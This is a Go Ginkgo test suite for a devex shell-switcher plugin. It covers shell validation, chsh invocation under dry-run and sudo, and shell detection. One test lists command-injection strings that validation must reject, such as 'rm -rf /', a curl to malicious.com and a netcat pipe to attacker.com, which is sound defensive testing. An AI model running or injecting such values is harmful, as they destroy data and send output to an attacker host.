package main_test

import (
	"context"
	"os"
	"os/user"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-shell"
)

var _ = Describe("Shell Switcher", func() {
	var plugin *main.ShellPlugin

	BeforeEach(func() {
		plugin = main.NewShellPlugin()
	})

	Describe("ValidateShell", func() {
		Context("with valid shells", func() {
			It("should accept bash", func() {
				Expect(plugin.ValidateShell("bash")).To(Succeed())
			})

			It("should accept zsh", func() {
				Expect(plugin.ValidateShell("zsh")).To(Succeed())
			})

			It("should accept fish", func() {
				Expect(plugin.ValidateShell("fish")).To(Succeed())
			})
		})

		Context("with invalid shells", func() {
			It("should reject powershell", func() {
				err := plugin.ValidateShell("powershell")
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid shell"))
				Expect(err.Error()).To(ContainSubstring("powershell"))
			})

			It("should reject cmd", func() {
				err := plugin.ValidateShell("cmd")
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid shell"))
			})

			It("should reject empty shell name", func() {
				err := plugin.ValidateShell("")
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("invalid shell"))
			})
		})

		Context("with dangerous input", func() {
			It("should reject shell names with special characters", func() {
				dangerousShells := []string{
					"bash; rm -rf /",
					"zsh && curl malicious.com",
					"fish | nc attacker.com 4444",
					"bash`whoami`",
					"zsh$(rm -rf /home)",
				}

				for _, shell := range dangerousShells {
					err := plugin.ValidateShell(shell)
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("invalid shell"))
				}
			})
		})
	})

	Describe("handleSwitch", func() {
		Context("when switching shells", func() {
			It("should require target shell", func() {
				req := sdktest.NewRequest("switch").Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("target shell"))
			})

			It("honors dry_run for a valid shell and explains the password prompt", func() {
				recorder := sdktest.NewRecorder(GinkgoT(), "which", "chsh")
				recorder.Script("which", []string{"zsh"}, sdktest.Response{Stdout: "/usr/bin/zsh\n"})
				req := sdktest.NewRequest("switch").
					Settings(map[string]any{"shell": "zsh"}).
					DryRun(true).
					Build()
				var resp sdk.Response
				var err error
				out := sdktest.CaptureStdout(GinkgoT(), func() {
					resp, err = sdktest.RunProvider(context.Background(), plugin, req)
				})
				Expect(err).NotTo(HaveOccurred())
				Expect(resp.Results).To(HaveLen(1))
				Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
				Expect(out).To(ContainSubstring("Would change the login shell"))
				Expect(out).To(ContainSubstring("/usr/bin/zsh"))
				Expect(out).To(ContainSubstring("password"))
				Expect(recorder.Calls("chsh")).To(BeEmpty())
			})

			It("describes a login shell change and password prompt without running chsh", func() {
				recorder := sdktest.NewRecorder(GinkgoT(), "which", "chsh")
				recorder.Script("which", []string{"zsh"}, sdktest.Response{Stdout: "/usr/bin/zsh\n"})
				req := sdktest.NewRequest("switch").
					Settings(map[string]any{"shell": "zsh"}).
					Build()
				desc, err := sdktest.DescribeProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				Expect(desc.Validate()).To(Succeed())
				Expect(desc.Actions).To(HaveLen(1))
				Expect(desc.Actions[0].Kind).To(Equal(sdk.ActionShell))
				Expect(desc.Actions[0].Target).To(Equal("/usr/bin/zsh"))
				Expect(desc.Actions[0].Detail).To(ContainSubstring("change login shell"))
				Expect(desc.Notes).To(ContainElement(ContainSubstring("password")))
				Expect(recorder.Calls("chsh")).To(BeEmpty())
			})

			It("refuses describe and dry-run switch when the target shell is not installed", func() {
				recorder := sdktest.NewRecorder(GinkgoT(), "which", "chsh")
				recorder.Script("which", []string{"fish"}, sdktest.Response{ExitCode: 1})

				_, err := sdktest.DescribeProvider(context.Background(), plugin, sdktest.NewRequest("switch").Settings(map[string]any{"shell": "fish"}).Build())
				Expect(err).To(MatchError(ContainSubstring("shell fish is not installed")))

				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("switch").Settings(map[string]any{"shell": "fish"}).DryRun(true).Build())
				Expect(err).To(MatchError(ContainSubstring("shell fish is not installed")))
				Expect(recorder.Calls("chsh")).To(BeEmpty())
			})
		})

		Context("when invoking chsh for the target user", func() {
			overrideResolver := func(elevated bool, current *user.User, lookup map[string]*user.User) {
				origResolver := sdk.NewPrivilegeResolver
				DeferCleanup(func() {
					sdk.NewPrivilegeResolver = origResolver
				})
				sdk.NewPrivilegeResolver = func() sdk.PrivilegeResolver {
					return sdk.PrivilegeResolver{
						Elevated: elevated,
						CurrentUser: func() (*user.User, error) {
							return current, nil
						},
						LookupUser: func(name string) (*user.User, error) {
							if u, ok := lookup[name]; ok {
								return u, nil
							}
							return nil, user.UnknownUserError(name)
						},
						Getenv: os.Getenv,
					}
				}
			}

			DescribeTable("passes the resolved username to chsh",
				func(elevated bool, sudoUser, expectedUser string, expectElevation bool) {
					recorder := sdktest.NewRecorder(GinkgoT(), "which", "chsh")
					recorder.Script("which", []string{"zsh"}, sdktest.Response{Stdout: "/usr/bin/zsh\n"})
					GinkgoT().Setenv("SUDO_USER", sudoUser)

					if elevated {
						root := &user.User{Username: "root", Uid: "0", Gid: "0", HomeDir: "/root"}
						alice := &user.User{Username: "alice", Uid: "1000", Gid: "1000", HomeDir: "/home/alice"}
						overrideResolver(true, root, map[string]*user.User{"alice": alice})
					}

					req := sdktest.NewRequest("switch").
						Settings(map[string]any{"shell": "zsh"}).
						Build()
					resp, err := sdktest.RunProvider(context.Background(), plugin, req)
					Expect(err).NotTo(HaveOccurred())
					Expect(resp.Results).To(HaveLen(1))
					Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))

					calls := recorder.Calls("chsh")
					Expect(calls).To(HaveLen(1))
					Expect(calls[0].Args).To(Equal([]string{"-s", "/usr/bin/zsh", expectedUser}))
					Expect(calls[0].ElevationRequested).To(Equal(expectElevation))
				},
				Entry("unelevated user", false, "", "devex-test-user", true),
				Entry("elevated with SUDO_USER=alice", true, "alice", "alice", false),
				Entry("elevated root without SUDO_USER", true, "", "root", false),
			)

			It("fails without calling chsh when SUDO_USER does not resolve", func() {
				recorder := sdktest.NewRecorder(GinkgoT(), "which", "chsh")
				recorder.Script("which", []string{"zsh"}, sdktest.Response{Stdout: "/usr/bin/zsh\n"})
				GinkgoT().Setenv("SUDO_USER", "ghost")

				root := &user.User{Username: "root", Uid: "0", Gid: "0", HomeDir: "/root"}
				overrideResolver(true, root, nil)

				req := sdktest.NewRequest("switch").
					Settings(map[string]any{"shell": "zsh"}).
					Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("resolve the user whose shell to change"))
				Expect(err.Error()).To(ContainSubstring("ghost"))
				Expect(recorder.Calls("chsh")).To(BeEmpty())
			})
		})
	})

	Describe("Shell Detection", func() {
		Context("DetectCurrentShell", func() {
			DescribeTable("should detect shell from environment", func(value, expected string) {
				GinkgoT().Setenv("SHELL", value)
				Expect(plugin.DetectCurrentShell()).To(Equal(expected))
			},
				Entry("absolute path", "/usr/bin/zsh", "zsh"),
				Entry("Git Bash on Windows", "C:/Program Files/Git/bin/bash.exe", "bash"),
				Entry("unset", "", "unknown"),
			)
		})
	})
})
